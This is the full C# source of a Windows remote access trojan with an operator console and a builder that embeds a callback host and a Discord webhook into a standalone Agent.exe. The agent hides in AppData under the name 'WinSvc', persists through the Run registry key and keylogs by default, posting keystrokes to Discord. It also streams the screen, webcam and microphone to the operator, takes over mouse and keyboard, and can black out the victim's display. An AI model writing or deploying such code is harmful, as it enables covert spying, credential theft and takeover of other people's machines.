using System;
using System.Collections.Generic;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Speech.Synthesis;
using System.Text;
using System.Text.Json;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using NAudio.CoreAudioApi;
using NAudio.Wave;
using OpenCvSharp;
using CvPoint = OpenCvSharp.Point;
using CvSize = OpenCvSharp.Size;
using Size = System.Drawing.Size;
using Encoder = System.Drawing.Imaging.Encoder;

namespace Vnc;

sealed class Config
{
    public string Host { get; set; } = "";
    public int Port { get; set; } = 5055;
    public string Webhook { get; set; } = "";
    public int Fps { get; set; } = 15;
    public int Quality { get; set; } = 55;
    public bool Autostart { get; set; } = true;
    public bool Keylog { get; set; } = true;
    public string Name { get; set; } = Environment.MachineName;
}

static class Discord
{
    static readonly HttpClient Http = Create();

    static HttpClient Create()
    {
        var h = new HttpClient(new HttpClientHandler { AllowAutoRedirect = true }) { Timeout = TimeSpan.FromSeconds(20) };
        h.DefaultRequestHeaders.UserAgent.ParseAdd("DiscordBot (https://venice.ai, 1.0)");
        h.DefaultRequestHeaders.Accept.ParseAdd("application/json");
        return h;
    }

    public static string Validate(string raw)
    {
        if (string.IsNullOrWhiteSpace(raw)) return "webhook is empty";
        if (!Uri.TryCreate(raw.Trim(), UriKind.Absolute, out var u)) return "not a URL";
        if (u.Scheme != Uri.UriSchemeHttps) return "must be https";
        if (u.AbsolutePath.IndexOf("/api/webhooks/", StringComparison.OrdinalIgnoreCase) < 0) return "missing /api/webhooks/";
        if (u.AbsolutePath.Trim('/').Split('/').Length < 4) return "truncated, expected <id>/<token>";
        return null;
    }

    static Uri Build(string raw, bool wait)
    {
        if (Validate(raw) != null) return null;
        var u = new Uri(raw.Trim());
        var host = u.Host.Equals("discordapp.com", StringComparison.OrdinalIgnoreCase) ? "discord.com" : u.Host;
        var sb = new StringBuilder().Append("https://").Append(host).Append(u.AbsolutePath);
        if (wait) sb.Append("?wait=true");
        return new Uri(sb.ToString());
    }

    public static async Task<(bool ok, string error)> SendAsync(string raw, string content)
    {
        var url = Build(raw, true);
        if (url == null) return (false, Validate(raw) ?? "bad webhook");
        if (string.IsNullOrWhiteSpace(content)) return (false, "empty");

        foreach (var chunk in Chunk(content, 1900))
        {
            var json = JsonSerializer.Serialize(new Dictionary<string, object>
            {
                ["content"] = chunk,
                ["allowed_mentions"] = new { parse = Array.Empty<string>() }
            });

            for (var attempt = 0; ; attempt++)
            {
                using var body = new StringContent(json, Encoding.UTF8, "application/json");
                using var res = await Http.PostAsync(url, body).ConfigureAwait(false);
                var text = await res.Content.ReadAsStringAsync().ConfigureAwait(false);
                if (res.IsSuccessStatusCode) break;

                if ((int)res.StatusCode == 429 && attempt < 3)
                {
                    var wait = 1.5;
                    try
                    {
                        using var doc = JsonDocument.Parse(text);
                        if (doc.RootElement.TryGetProperty("retry_after", out var ra)) wait = ra.GetDouble() + 0.3;
                    }
                    catch { }
                    await Task.Delay(TimeSpan.FromSeconds(Math.Clamp(wait, 0.5, 10))).ConfigureAwait(false);
                    continue;
                }
                if ((int)res.StatusCode >= 500 && attempt < 2) { await Task.Delay(800).ConfigureAwait(false); continue; }
                return (false, $"{(int)res.StatusCode}: {text}");
            }
        }
        return (true, null);
    }

    static IEnumerable<string> Chunk(string s, int max)
    {
        while (s.Length > max)
        {
            var cut = s.LastIndexOf('\n', max);
            if (cut < max / 2) cut = max;
            yield return s[..cut];
            s = s[cut..].TrimStart('\n');
        }
        if (s.Length > 0) yield return s;
    }
}

static class Native
{
    [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vk);
    [DllImport("user32.dll")] public static extern int GetKeyboardState(byte[] state);
    [DllImport("user32.dll")] public static extern uint MapVirtualKey(uint code, uint mapType);
    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    public static extern int ToUnicode(uint vk, uint scan, byte[] state, StringBuilder buf, int size, uint flags);
    [DllImport("user32.dll")] public static extern bool SetCursorPos(int x, int y);
    [DllImport("user32.dll")] public static extern void mouse_event(uint flag, uint dx, uint dy, int data, IntPtr extra);
    [DllImport("user32.dll")] public static extern void keybd_event(byte vk, byte scan, uint flag, IntPtr extra);
    [DllImport("user32.dll")] public static extern int GetSystemMetrics(int index);
}

static class Keylog
{
    const uint MAPVK_VK_TO_VSC = 0;
    static readonly object Gate = new();
    static readonly StringBuilder Buf = new();
    static readonly bool[] Held = new bool[256];
    static readonly byte[] State = new byte[256];
    static volatile bool _on;
    static string _url;
    static Thread _worker;

    public static void Configure(string webhook) => _url = webhook;

    public static void Set(bool on)
    {
        _on = on;
        if (on && _worker == null)
            (_worker = new Thread(Loop) { IsBackground = true, Priority = ThreadPriority.BelowNormal }).Start();
        if (!on) new Thread(Flush) { IsBackground = true }.Start();
    }

    static void Loop()
    {
        var tick = 0;
        while (true)
        {
            try { if (_on) { Scan(); if (++tick >= 330) { tick = 0; Flush(); } } }
            catch { }
            Thread.Sleep(15);
        }
    }

    static void Scan()
    {
        for (var vk = 8; vk < 255; vk++)
        {
            if (vk <= 6) continue;
            var down = (Native.GetAsyncKeyState(vk) & 0x8000) != 0;
            if (down == Held[vk]) continue;
            Held[vk] = down;
            if (down) Press(vk);
        }
    }

    static void Press(int vk)
    {
        switch (vk)
        {
            case 0x0D: Append("\n"); new Thread(Flush) { IsBackground = true }.Start(); return;
            case 0x08: Append("[<]"); return;
            case 0x09: Append("[tab]"); return;
            case 0x20: Append(" "); return;
        }
        if (vk is >= 0x70 and <= 0x7B) { Append($"[F{vk - 0x6F}]"); return; }

        Native.GetKeyboardState(State);
        var sb = new StringBuilder(8);
        if (Native.ToUnicode((uint)vk, Native.MapVirtualKey((uint)vk, MAPVK_VK_TO_VSC), State, sb, sb.Capacity, 0) <= 0) return;
        var s = sb.ToString();
        if (s.Length == 0 || char.IsControl(s[0])) return;
        Append(s);
    }

    static void Append(string s) { lock (Gate) Buf.Append(s); }

    static void Flush()
    {
        if (string.IsNullOrEmpty(_url)) return;
        string text;
        lock (Gate)
        {
            if (Buf.Length == 0) return;
            text = Buf.ToString();
            Buf.Clear();
        }
        var (ok, _) = Discord.SendAsync(_url, $"**{Environment.MachineName}** `{DateTime.Now:HH:mm:ss}`\n{text}")
                                    .GetAwaiter().GetResult();
        if (!ok) lock (Gate) Buf.Insert(0, text);
    }
}

static class Agent
{
    internal static readonly byte[] Magic = "VNCFG001"u8.ToArray();
    static NetworkStream _out;
    static Config _cfg;
    static volatile bool _screen, _cam;
    static Form _black;

    public static void Run()
    {
        _cfg = Load() ?? new Config { Host = "127.0.0.1" };
        if (_cfg.Autostart) Install();
        Keylog.Configure(_cfg.Webhook);
        if (_cfg.Keylog) Keylog.Set(true);

        if (!string.IsNullOrWhiteSpace(_cfg.Webhook))
            Task.Run(() => Discord.SendAsync(_cfg.Webhook, $"**{_cfg.Name}** online"));

        while (true)
        {
            try
            {
                using var tcp = new TcpClient { NoDelay = true };
                tcp.Connect(_cfg.Host, _cfg.Port);
                _out = tcp.GetStream();
                Send(4, Encoding.UTF8.GetBytes(_cfg.Name));
                Session();
            }
            catch { }
            _out = null;
            Thread.Sleep(5000);
        }
    }

    static Config Load()
    {
        foreach (var path in new[] { Environment.ProcessPath, Path.Combine(AppContext.BaseDirectory, "agent.cfg") })
        {
            try
            {
                if (path == null || !File.Exists(path)) continue;
                if (path.EndsWith(".cfg", StringComparison.OrdinalIgnoreCase))
                    return JsonSerializer.Deserialize<Config>(File.ReadAllText(path));
                var c = ReadEmbedded(path);
                if (c != null) return c;
            }
            catch { }
        }
        return null;
    }

    static Config ReadEmbedded(string path)
    {
        using var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
        if (fs.Length < 12) return null;
        var magic = new byte[8];
        fs.Seek(-8, SeekOrigin.End);
        if (fs.Read(magic, 0, 8) != 8 || !magic.SequenceEqual(Magic)) return null;
        fs.Seek(-12, SeekOrigin.End);
        var lenb = new byte[4];
        fs.ReadExactly(lenb);
        var len = BitConverter.ToInt32(lenb);
        if (len <= 0 || len > 65536 || len > fs.Length - 12) return null;
        fs.Seek(-12 - len, SeekOrigin.End);
        var buf = new byte[len];
        fs.ReadExactly(buf);
        return JsonSerializer.Deserialize<Config>(Encoding.UTF8.GetString(buf));
    }

    static void Install()
    {
        var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinSvc");
        Directory.CreateDirectory(dir);
        var exe = Path.Combine(dir, "Agent.exe");
        var src = Environment.ProcessPath;
        if (src == null || string.Equals(src, exe, StringComparison.OrdinalIgnoreCase)) return;

        File.Copy(src, exe, true);
        using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(
            @"Software\Microsoft\Windows\CurrentVersion\Run", true))
            k?.SetValue("WinSvc", $"\"{exe}\"");
    }

    static void Session()
    {
        var reader = new StreamReader(_out, Encoding.ASCII);
        string line;
        while ((line = reader.ReadLine()) != null)
        {
            var p = line.Split('|');
            switch (p[0])
            {
                case "M":
                    SetCursor(Parse(p[1]), Parse(p[2]));
                    break;
                case "D": Down(p[1] == "r"); break;
                case "U": Up(p[1] == "r"); break;
                case "W": Native.mouse_event(0x0800, 0, 0, (int)Parse(p[1]), IntPtr.Zero); break;
                case "KD": Native.keybd_event((byte)Parse(p[1]), 0, 0, IntPtr.Zero); break;
                case "KU": Native.keybd_event((byte)Parse(p[1]), 0, 0x0002, IntPtr.Zero); break;
                case "SCREEN": Screen(p[1] == "1"); break;
                case "CAM": Cam(p[1] == "1"); break;
                case "BLACK": Black(p[1] == "1"); break;
                case "KEYLOG": Keylog.Set(p[1] == "1"); break;
                case "VOL": Volume((int)Parse(p[1])); break;
                case "SAY": Say(line[(line.IndexOf('|') + 1)..]); break;
                case "MIC": Task.Run(() => Mic((int)Parse(p[1]))); break;
            }
        }
        _screen = _cam = false;
    }

    static float Parse(string s) => float.TryParse(s, System.Globalization.NumberStyles.Float,
        System.Globalization.CultureInfo.InvariantCulture, out var v) ? v : 0;

    static void Send(byte kind, byte[] data)
    {
        var s = _out;
        if (s == null) return;
        try
        {
            lock (s)
            {
                var head = new byte[5];
                BitConverter.GetBytes(data.Length).CopyTo(head, 0);
                head[4] = kind;
                s.Write(head, 0, 5);
                s.Write(data, 0, data.Length);
            }
        }
        catch { }
    }

    // ---- control ----
    static void SetCursor(float nx, float ny)
    {
        var vx = Native.GetSystemMetrics(76);
        var vy = Native.GetSystemMetrics(77);
        var w = Math.Max(Native.GetSystemMetrics(78), 1);
        var h = Math.Max(Native.GetSystemMetrics(79), 1);
        Native.SetCursorPos(vx + (int)(Math.Clamp(nx, 0, 1) * (w - 1)), vy + (int)(Math.Clamp(ny, 0, 1) * (h - 1)));
    }

    static void Down(bool right) => Native.mouse_event(right ? 0x0008u : 0x0002u, 0, 0, 0, IntPtr.Zero);
    static void Up(bool right) => Native.mouse_event(right ? 0x0010u : 0x0004u, 0, 0, 0, IntPtr.Zero);

    // ---- screen ----
    static void Screen(bool on)
    {
        if (on == _screen) return;
        _screen = on;
        if (!on) return;
        new Thread(() =>
        {
            while (_screen && _out != null)
            {
                try
                {
                    var vx = Native.GetSystemMetrics(76);
                    var vy = Native.GetSystemMetrics(77);
                    var w = Native.GetSystemMetrics(78);
                    var h = Native.GetSystemMetrics(79);
                    if (w <= 0 || h <= 0) { Thread.Sleep(200); continue; }

                    var scale = w > 1600 ? 1600d / w : 1d;
                    using var bmp = new Bitmap((int)(w * scale), (int)(h * scale));
                    using (var g = Graphics.FromImage(bmp))
                        g.CopyFromScreen(vx, vy, 0, 0, bmp.Size);

                    Send(1, Jpeg(bmp, _cfg.Quality));
                    Thread.Sleep(Math.Max(1000 / Math.Max(_cfg.Fps, 1), 40));
                }
                catch { Thread.Sleep(300); }
            }
        }) { IsBackground = true }.Start();
    }

    static byte[] Jpeg(Bitmap bmp, int quality)
    {
        using var ms = new MemoryStream();
        var codec = ImageCodecInfo.GetImageEncoders().First(c => c.FormatID == ImageFormat.Jpeg.Guid);
        using var ep = new EncoderParameters(1);
        ep.Param[0] = new EncoderParameter(Encoder.Quality, (long)Math.Clamp(quality, 20, 95));
        bmp.Save(ms, codec, ep);
        return ms.ToArray();
    }

    // ---- camera ----
    static void Cam(bool on)
    {
        if (on == _cam) return;
        _cam = on;
        if (!on) return;
        new Thread(() =>
        {
            VideoCapture cap = null;
            try
            {
                cap = new VideoCapture(0, VideoCaptureAPIs.DSHOW);
                if (!cap.IsOpened()) cap = new VideoCapture(0);
                if (!cap.IsOpened()) { Send(4, Encoding.ASCII.GetBytes("no camera")); return; }

                using var frame = new Mat();
                while (_cam && _out != null)
                {
                    if (!cap.Read(frame) || frame.Empty()) { Thread.Sleep(200); continue; }
                    Cv2.Resize(frame, frame, new CvSize(640, 480));
                    Cv2.ImEncode(".jpg", frame, out var buf, new ImageEncodingParam(ImwriteFlags.JpegQuality, 60));
                    Send(2, buf);
                    Thread.Sleep(120);
                }
            }
            catch { }
            finally { cap?.Dispose(); }
        }) { IsBackground = true }.Start();
    }

    // ---- black screen ----
    static void Black(bool on)
    {
        if (on)
        {
            if (_black != null) return;
            var t = new Thread(() =>
            {
                _black = new Form
                {
                    FormBorderStyle = FormBorderStyle.None,
                    WindowState = FormWindowState.Maximized,
                    TopMost = true,
                    BackColor = Color.Black,
                    ShowInTaskbar = false,
                    StartPosition = FormStartPosition.Manual,
                    Bounds = new Rectangle(
                        Native.GetSystemMetrics(76), Native.GetSystemMetrics(77),
                        Native.GetSystemMetrics(78), Native.GetSystemMetrics(79))
                };
                Cursor.Hide();
                _black.Shown += (_, _) => Cursor.Hide();
                Application.Run(_black);
            });
            t.SetApartmentState(ApartmentState.STA);
            t.IsBackground = true;
            t.Start();
        }
        else
        {
            var f = _black;
            _black = null;
            try { f?.BeginInvoke(new Action(() => { Cursor.Show(); f.Close(); })); } catch { }
        }
    }

    // ---- mic ----
    static void Mic(int seconds)
    {
        seconds = Math.Clamp(seconds, 1, 120);
        try
        {
            var wf = new WaveFormat(16000, 16, 1);
            using var pcm = new MemoryStream();
            using var src = new WaveInEvent { WaveFormat = wf, BufferMilliseconds = 100 };
            var stopped = new ManualResetEventSlim();

            src.DataAvailable += (_, e) => pcm.Write(e.Buffer, 0, e.BytesRecorded);
            src.RecordingStopped += (_, _) => stopped.Set();

            src.StartRecording();
            stopped.Wait(TimeSpan.FromSeconds(seconds));
            src.StopRecording();
            stopped.Wait(2000);

            var raw = pcm.ToArray();
            if (raw.Length == 0) { Send(4, Encoding.ASCII.GetBytes("no microphone")); return; }

            using var wav = new MemoryStream();
            using (var w = new WaveFileWriter(wav, wf)) { w.Write(raw, 0, raw.Length); w.Flush(); }
            Send(3, wav.ToArray());
        }
        catch (Exception ex) { Send(4, Encoding.ASCII.GetBytes("mic: " + ex.Message)); }
    }

    // ---- volume ----
    static void Volume(int pct)
    {
        try
        {
            using var en = new MMDeviceEnumerator();
            using var dev = en.GetDefaultAudioEndpoint(DataFlow.Render, Role.Multimedia);
            dev.AudioEndpointVolume.MasterVolumeLevelScalar = Math.Clamp(pct, 0, 100) / 100f;
        }
        catch { }
    }

    // ---- speech ----
    static void Say(string text)
    {
        if (string.IsNullOrWhiteSpace(text)) return;
        var t = new Thread(() =>
        {
            try { using var sp = new SpeechSynthesizer(); sp.Speak(text); } catch { }
        });
        t.SetApartmentState(ApartmentState.STA);
        t.IsBackground = true;
        t.Start();
    }
}

sealed class Operator : Form
{
    readonly TextBox host = new() { Width = 150 };
    readonly TextBox port = new() { Width = 60, Text = "5055" };
    readonly Button listen = new() { Text = "Listen", Width = 90 };
    readonly Button mouseBtn = new() { Text = "MOUSE", Width = 90, Height = 30 };
    readonly Button keyBtn = new() { Text = "KEYBOARD", Width = 100, Height = 30 };
    readonly Button keylogBtn = new() { Text = "Keylog off", Width = 90 };
    readonly Button blackBtn = new() { Text = "Black off", Width = 80 };
    readonly Button camBtn = new() { Text = "Camera off", Width = 90 };
    readonly Button micBtn = new() { Text = "Record", Width = 70 };
    readonly Button volBtn = new() { Text = "Set", Width = 50 };
    readonly Button sayBtn = new() { Text = "Say", Width = 50 };
    readonly NumericUpDown micSecs = new() { Minimum = 1, Maximum = 120, Value = 10, Width = 55 };
    readonly NumericUpDown vol = new() { Minimum = 0, Maximum = 100, Value = 50, Width = 55 };
    readonly TextBox sayText = new() { Width = 220 };
    readonly PictureBox view = new() { Dock = DockStyle.Fill, SizeMode = PictureBoxSizeMode.Zoom, BackColor = Color.Black };
    readonly PictureBox cam = new() { Dock = DockStyle.Right, Width = 320, SizeMode = PictureBoxSizeMode.Zoom, BackColor = Color.Black };
    readonly Label status = new() { Dock = DockStyle.Bottom, Height = 20, Text = " idle" };

    readonly bool[] flags = new bool[3];
    TcpListener server;
    TcpClient client;
    NetworkStream stream;
    volatile bool live;
    bool mouseOn, keyOn;

    public Operator()
    {
        Text = "Operator";
        Size = new Size(1280, 800);
        KeyPreview = true;

        host.Text = LocalIp();

        var top = new FlowLayoutPanel { Dock = DockStyle.Top, Height = 36, Padding = new Padding(6) };
        top.Controls.AddRange(new Control[] { host, port, listen });

        var modes = new FlowLayoutPanel { Dock = DockStyle.Top, Height = 38, Padding = new Padding(6) };
        modes.Controls.AddRange(new Control[] { mouseBtn, keyBtn });

        var bottom = new FlowLayoutPanel { Dock = DockStyle.Bottom, Height = 74, Padding = new Padding(6) };
        bottom.Controls.AddRange(new Control[]
        {
            keylogBtn, blackBtn, camBtn,
            new Label { Text = "mic s", Width = 40, Padding = new Padding(0, 8, 0, 0) }, micSecs, micBtn,
            new Label { Text = "vol", Width = 30, Padding = new Padding(0, 8, 0, 0) }, vol, volBtn,
            sayText, sayBtn
        });

        Controls.Add(view);
        Controls.Add(cam);
        Controls.Add(modes);
        Controls.Add(top);
        Controls.Add(bottom);
        Controls.Add(status);

        listen.Click += (_, _) => { if (live) Stop(); else Start(); };
        FormClosing += (_, _) => Stop();

        mouseBtn.Click += (_, _) => { mouseOn = !mouseOn; mouseBtn.Text = mouseOn ? "MOUSE ON" : "MOUSE"; };
        keyBtn.Click += (_, _) => { keyOn = !keyOn; keyBtn.Text = keyOn ? "KEYS ON" : "KEYBOARD"; };

        keylogBtn.Click += (_, _) => Toggle("KEYLOG", keylogBtn, "Keylog");
        blackBtn.Click += (_, _) => Toggle("BLACK", blackBtn, "Black");
        camBtn.Click += (_, _) => Toggle("CAM", camBtn, "Camera");
        micBtn.Click += (_, _) => Send("MIC|" + (int)micSecs.Value);
        volBtn.Click += (_, _) => Send("VOL|" + (int)vol.Value);
        sayBtn.Click += (_, _) => { if (sayText.Text.Length > 0) Send("SAY|" + sayText.Text); };

        view.MouseMove += OnMove;
        view.MouseDown += (_, e) => { if (mouseOn) Send(e.Button == MouseButtons.Right ? "D|r" : "D|l"); };
        view.MouseUp += (_, e) => { if (mouseOn) Send(e.Button == MouseButtons.Right ? "U|r" : "U|l"); };
        view.MouseWheel += (_, e) => { if (mouseOn) Send("W|" + e.Delta); };

        KeyDown += (_, e) => { if (keyOn) Send("KD|" + e.KeyValue); };
        KeyUp += (_, e) => { if (keyOn) Send("KU|" + e.KeyValue); };
    }

    protected override bool IsInputKey(Keys k) => true;

    static string LocalIp()
    {
        try
        {
            return Dns.GetHostAddresses(Dns.GetHostName())
                      .First(a => a.AddressFamily == AddressFamily.InterNetwork).ToString();
        }
        catch { return "127.0.0.1"; }
    }

    void Toggle(string cmd, Button b, string label)
    {
        var i = cmd switch { "KEYLOG" => 0, "BLACK" => 1, _ => 2 };
        flags[i] = !flags[i];
        b.Text = $"{label} {(flags[i] ? "on" : "off")}";
        Send($"{cmd}|{(flags[i] ? "1" : "0")}");
    }

    Rectangle ImageRect()
    {
        var img = view.Image;
        if (img == null) return Rectangle.Empty;
        var s = Math.Min(view.Width / (double)img.Width, view.Height / (double)img.Height);
        var w = (int)(img.Width * s);
        var h = (int)(img.Height * s);
        return new Rectangle((view.Width - w) / 2, (view.Height - h) / 2, w, h);
    }

    void OnMove(object s, MouseEventArgs e)
    {
        if (!mouseOn) return;
        var r = ImageRect();
        if (r.IsEmpty || !r.Contains(e.Location)) return;
        Send($"M|{(e.X - r.X) / (double)r.Width:F5}|{(e.Y - r.Y) / (double)r.Height:F5}");
    }

    void Send(string line)
    {
        var st = stream;
        if (!live || st == null || line.Length == 0) return;
        try
        {
            var b = Encoding.ASCII.GetBytes(line + "\n");
            lock (st) st.Write(b, 0, b.Length);
        }
        catch { Stop(); }
    }

    void Start()
    {
        try
        {
            server = new TcpListener(IPAddress.Any, int.Parse(port.Text));
            server.Start();
            live = true;
            listen.Text = "Stop";
            status.Text = $" waiting on {port.Text}";
            new Thread(Accept) { IsBackground = true }.Start();
        }
        catch (Exception ex) { status.Text = " " + ex.Message; }
    }

    void Accept()
    {
        try
        {
            client = server.AcceptTcpClient();
            client.NoDelay = true;
            stream = client.GetStream();
            BeginInvoke(new Action(() =>
            {
                status.Text = " agent " + ((IPEndPoint)client.Client.RemoteEndPoint).Address;
                Send("SCREEN|1");
            }));
            Pump();
        }
        catch { }
    }

    void Pump()
    {
        var head = new byte[5];
        try
        {
            while (live)
            {
                Read(head, 5);
                var len = BitConverter.ToInt32(head, 0);
                var kind = head[4];
                var buf = new byte[len];
                Read(buf, len);

                if (kind == 4) { BeginInvoke(new Action(() => status.Text = " " + Encoding.ASCII.GetString(buf))); continue; }

                if (kind == 3)
                {
                    var file = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                        $"mic-{DateTime.Now:HHmmss}.wav");
                    File.WriteAllBytes(file, buf);
                    BeginInvoke(new Action(() => status.Text = " saved " + Path.GetFileName(file)));
                    continue;
                }

                Image img;
                using (var ms = new MemoryStream(buf))
                using (var tmp = Image.FromStream(ms))
                    img = new Bitmap(tmp);

                BeginInvoke(new Action(() =>
                {
                    var box = kind == 2 ? cam : view;
                    var old = box.Image;
                    box.Image = img;
                    old?.Dispose();
                }));
            }
        }
        catch { }
        finally { BeginInvoke(new Action(() => { if (live) Stop(); })); }
    }

    void Read(byte[] buf, int n)
    {
        var got = 0;
        while (got < n)
        {
            var r = stream.Read(buf, got, n - got);
            if (r <= 0) throw new IOException("closed");
            got += r;
        }
    }

    void Stop()
    {
        live = false;
        try { stream?.Close(); } catch { }
        try { client?.Close(); } catch { }
        try { server?.Stop(); } catch { }
        stream = null; client = null; server = null;
        if (IsHandleCreated && !IsDisposed)
        {
            BeginInvoke(new Action(() =>
            {
                listen.Text = "Listen";
                status.Text = " stopped";
                mouseOn = keyOn = false;
                mouseBtn.Text = "MOUSE";
                keyBtn.Text = "KEYBOARD";
            }));
        }
    }
}

sealed class Builder : Form
{
    readonly TextBox host = new() { Width = 220 };
    readonly NumericUpDown port = new() { Minimum = 1, Maximum = 65535, Value = 5055, Width = 80 };
    readonly TextBox webhook = new() { Width = 520 };
    readonly NumericUpDown fps = new() { Minimum = 1, Maximum = 30, Value = 15, Width = 60 };
    readonly NumericUpDown quality = new() { Minimum = 20, Maximum = 95, Value = 55, Width = 60 };
    readonly CheckBox autostart = new() { Text = "Start with Windows", Checked = true, AutoSize = true };
    readonly CheckBox keylog = new() { Text = "Keylog on start", Checked = true, AutoSize = true };
    readonly TextBox output = new()
    {
        Width = 380,
        Text = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Desktop), "agent-build")
    };
    readonly TextBox log = new() { Multiline = true, Height = 150, Width = 600, ReadOnly = true, ScrollBars = ScrollBars.Vertical };

    public Builder()
    {
        Text = "Build agent";
        Size = new Size(660, 560);

        var grid = new TableLayoutPanel { Dock = DockStyle.Fill, Padding = new Padding(12), ColumnCount = 2 };
        grid.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 140));
        grid.ColumnStyles.Add(new ColumnStyle(SizeType.Percent, 100));

        void Row(string label, Control c)
        {
            grid.Controls.Add(new Label { Text = label, AutoSize = true, Padding = new Padding(0, 6, 0, 0) });
            grid.Controls.Add(c);
        }

        Row("Your host", host);
        Row("Port", port);
        Row("Webhook", webhook);
        Row("FPS", fps);
        Row("JPEG quality", quality);
        Row("", autostart);
        Row("", keylog);
        Row("Output folder", output);

        var build = new Button { Text = "Build agent", Height = 34, Dock = DockStyle.Top };
        var test = new Button { Text = "Test webhook", Height = 30, Dock = DockStyle.Top };

        grid.Controls.Add(new Label());
        grid.Controls.Add(build);
        grid.Controls.Add(new Label());
        grid.Controls.Add(test);
        grid.Controls.Add(new Label { Text = "Log" });
        grid.Controls.Add(log);

        Controls.Add(grid);
        build.Click += (_, _) => Build();
        test.Click += (_, _) => Test();
    }

    void Note(string s)
    {
        if (log.InvokeRequired) { log.BeginInvoke(new Action(() => Note(s))); return; }
        log.AppendText($"{DateTime.Now:HH:mm:ss}  {s}{Environment.NewLine}");
    }

    void Build()
    {
        if (string.IsNullOrWhiteSpace(host.Text)) { Note("enter your host first"); return; }
        if (!string.IsNullOrWhiteSpace(webhook.Text))
        {
            var problem = Discord.Validate(webhook.Text);
            if (problem != null) { Note("webhook: " + problem); return; }
        }

        try
        {
            var src = Environment.ProcessPath;
            if (src == null) { Note("cannot resolve own path"); return; }

            Directory.CreateDirectory(output.Text);
            var dst = Path.Combine(output.Text, "Agent.exe");
            var tmp = dst + ".tmp";

            var cfg = new Config
            {
                Host = host.Text.Trim(),
                Port = (int)port.Value,
                Webhook = webhook.Text.Trim(),
                Fps = (int)fps.Value,
                Quality = (int)quality.Value,
                Autostart = autostart.Checked,
                Keylog = keylog.Checked
            };

            File.Copy(src, tmp, true);

            var json = Encoding.UTF8.GetBytes(JsonSerializer.Serialize(cfg));
            using (var fs = new FileStream(tmp, FileMode.Append))
            {
                fs.Write(json, 0, json.Length);
                fs.Write(BitConverter.GetBytes(json.Length), 0, 4);
                fs.Write("VNCFG001"u8);
            }

            File.Move(tmp, dst, true);

            Note("built " + dst);
            Note($"agent dials {cfg.Host}:{cfg.Port} on its own, listen there first");
            Note("ship only Agent.exe, the config lives inside it");
        }
        catch (Exception ex) { Note("failed: " + ex.Message); }
    }

    void Test()
    {
        var problem = Discord.Validate(webhook.Text);
        if (problem != null) { Note("webhook: " + problem); return; }
        Note("testing...");
        var (ok, err) = Discord.SendAsync(webhook.Text, "**webhook test** — console can reach this channel.")
                              .GetAwaiter().GetResult();
        Note(ok ? "delivered" : err);
    }
}

static class Program
{
    static bool HasConfig()
    {
        try
        {
            var p = Environment.ProcessPath;
            if (p == null) return false;
            using var fs = new FileStream(p, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
            if (fs.Length < 12) return false;
            var m = new byte[8];
            fs.Seek(-8, SeekOrigin.End);
            return fs.Read(m, 0, 8) == 8 && m.SequenceEqual(Agent.Magic);
        }
        catch { return false; }
    }

    [STAThread]
    static void Main(string[] args)
    {
        ApplicationConfiguration.Initialize();

        var forceConsole = args.Any(a => a is "-c" or "--console" or "/console");
        if (forceConsole || !HasConfig())
        {
            var tabs = new TabControl { Dock = DockStyle.Fill };
            var build = new TabPage("Builder");
            var session = new TabPage("Session");

            var builder = new Builder { TopLevel = false, FormBorderStyle = FormBorderStyle.None, Dock = DockStyle.Fill };
            var remote = new Operator { TopLevel = false, FormBorderStyle = FormBorderStyle.None, Dock = DockStyle.Fill };

            build.Controls.Add(builder);
            session.Controls.Add(remote);
            tabs.TabPages.Add(build);
            tabs.TabPages.Add(session);

            var form = new Form { Text = "Console", Size = new Size(1300, 840) };
            form.Controls.Add(tabs);
            form.Show();
            builder.Show();
            remote.Show();
            Application.Run(form);
            return;
        }

        Agent.Run();
    }
}
